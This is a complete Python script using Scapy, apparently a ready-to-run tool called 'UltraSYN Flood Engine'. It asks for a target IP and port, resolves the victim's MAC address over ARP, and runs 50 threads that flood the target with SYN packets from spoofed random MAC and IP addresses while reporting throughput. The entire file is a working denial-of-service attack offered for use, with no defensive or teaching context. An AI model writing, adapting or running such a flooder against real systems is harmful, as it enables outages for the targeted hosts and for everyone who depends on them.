#!/usr/bin/env python3
"""
UltraSYNFlood - ARP auto-discovery + maximum throughput SYN flood
Usage: sudo python3 ultrasyn.py
"""

from scapy.all import *
import threading
import random
import sys
import time
import os
import signal

# ===== CONFIG =====
NUM_THREADS = 50         # worker threads
RAM_LIMIT_MB = 1000      # memory cap ~1GB
BURST_SIZE = 5000        # packets per burst (reduces lock contention)
SLEEP_ON_FULL = 0.001    # 1ms pause if queue is full
# ==================

stop_event = threading.Event()
queue_sem = threading.Semaphore(RAM_LIMIT_MB * 20)  # ~20 pkts per MB
packets_sent = 0
lock = threading.Lock()

def get_victim_mac(ip):
    """Auto-discover victim MAC address using ARP."""
    print(f"[*] Resolving MAC for {ip}...")
    mac = getmacbyip(ip)
    if mac is None:
        print(f"[-] Could not resolve MAC for {ip}. Trying ARP broadcast...")
        ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip), timeout=3, verbose=0)
        if ans:
            mac = ans[0][1].hwsrc
        else:
            print("[-] MAC resolution failed. Check connectivity.")
            sys.exit(1)
    print(f"[+] Victim MAC: {mac}")
    return mac

def get_interface():
    """Auto-select the best interface."""
    iface = conf.iface
    print(f"[*] Using interface: {iface}")
    return iface

def random_mac():
    """Generate a random locally-administered unicast MAC."""
    first = random.randint(0x02, 0xFE) | 0x02  # locally administered, unicast
    return f"{first:02x}:{':'.join(f'{random.randint(0,255):02x}' for _ in range(5))}"

def random_ip():
    """Generate a plausible random source IP."""
    first = random.choice([10, 172, 192, random.randint(1, 223)])
    if first == 172:
        second = random.randint(16, 31)
    elif first == 192:
        second = 168
    elif first == 10:
        second = random.randint(0, 255)
    else:
        second = random.randint(0, 255)
    third = random.randint(0, 255)
    fourth = random.randint(1, 254)
    return f"{first}.{second}.{third}.{fourth}"

def build_burst(victim_mac, victim_ip, count=BURST_SIZE):
    """Pre-build a burst of randomized SYN packets."""
    burst = []
    for _ in range(count):
        pkt = Ether(src=random_mac(), dst=victim_mac) / \
              IP(src=random_ip(), dst=victim_ip, ttl=random.randint(64, 255), id=random.randint(1, 65535)) / \
              TCP(sport=random.randint(1024, 65535), dport=22, flags="S",
                  seq=random.randint(0, 2**32-1), window=random.randint(1024, 65535))
        burst.append(pkt)
    return burst

def flood_worker(victim_mac, victim_ip, iface):
    """Worker thread: maintains own L2 socket, sends bursts."""
    try:
        sock = conf.L2socket(iface=iface)
    except Exception as e:
        print(f"[-] Socket error: {e}")
        return

    while not stop_event.is_set():
        # Acquire semaphore permits (blocks if we exceed RAM limit)
        if not queue_sem.acquire(blocking=True, timeout=0.5):
            time.sleep(SLEEP_ON_FULL)
            continue

        # Build and send a burst
        burst = build_burst(victim_mac, victim_ip)
        for pkt in burst:
            if stop_event.is_set():
                break
            try:
                sock.send(pkt)
                with lock:
                    global packets_sent
                    packets_sent += 1
            except Exception:
                pass
        queue_sem.release()

    sock.close()

def stats_printer():
    """Print throughput stats every second."""
    global packets_sent
    while not stop_event.is_set():
        time.sleep(1)
        with lock:
            pps = packets_sent
            packets_sent = 0
        if pps > 0:
            mbps = (pps * 64 * 8) / (1000 * 1000)  # rough: ~64 bytes * 8 bits
            print(f"\r[+] {pps} pkt/s | ~{mbps:.1f} Mbps  ", end="", flush=True)

def signal_handler(sig, frame):
    print("\n[!] Shutting down...")
    stop_event.set()
    sys.exit(0)

def main():
    signal.signal(signal.SIGINT, signal_handler)

    print("""
    ╔══════════════════════════════════════════╗
    ║        UltraSYN Flood Engine v3.0        ║
    ║    ARP auto-discovery | 1GB RAM limit    ║
    ╚══════════════════════════════════════════╝
    """)

    victim_ip = input("Enter target IP: ").strip()
    port = input("Enter target port (default 22): ").strip() or "22"
    port = int(port)

    # Need root for raw sockets
    if os.geteuid() != 0:
        print("[-] Must run as root (sudo)")
        sys.exit(1)

    # Discover MAC
    iface = get_interface()
    victim_mac = get_victim_mac(victim_ip)

    print(f"[*] Target: {victim_ip}:{port}")
    print(f"[*] Starting {NUM_THREADS} flood threads (RAM capped ~1GB)...")
    print("[*] Press Ctrl+C to stop\n")

    # Start stats thread
    t_stats = threading.Thread(target=stats_printer, daemon=True)
    t_stats.start()

    # Patch build_burst closure to use user-specified port
    global build_burst
    orig_build = build_burst
    def build_burst(mac, ip, count=BURST_SIZE):
        burst = []
        for _ in range(count):
            pkt = Ether(src=random_mac(), dst=mac) / \
                  IP(src=random_ip(), dst=ip, ttl=random.randint(64, 255), id=random.randint(1, 65535)) / \
                  TCP(sport=random.randint(1024, 65535), dport=port, flags="S",
                      seq=random.randint(0, 2**32-1), window=random.randint(1024, 65535))
            burst.append(pkt)
        return burst

    # Start flood workers
    threads = []
    for i in range(NUM_THREADS):
        t = threading.Thread(target=flood_worker, args=(victim_mac, victim_ip, iface), daemon=True)
        t.start()
        threads.append(t)

    # Keep alive
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        signal_handler(None, None)

if __name__ == "__main__":
    main()
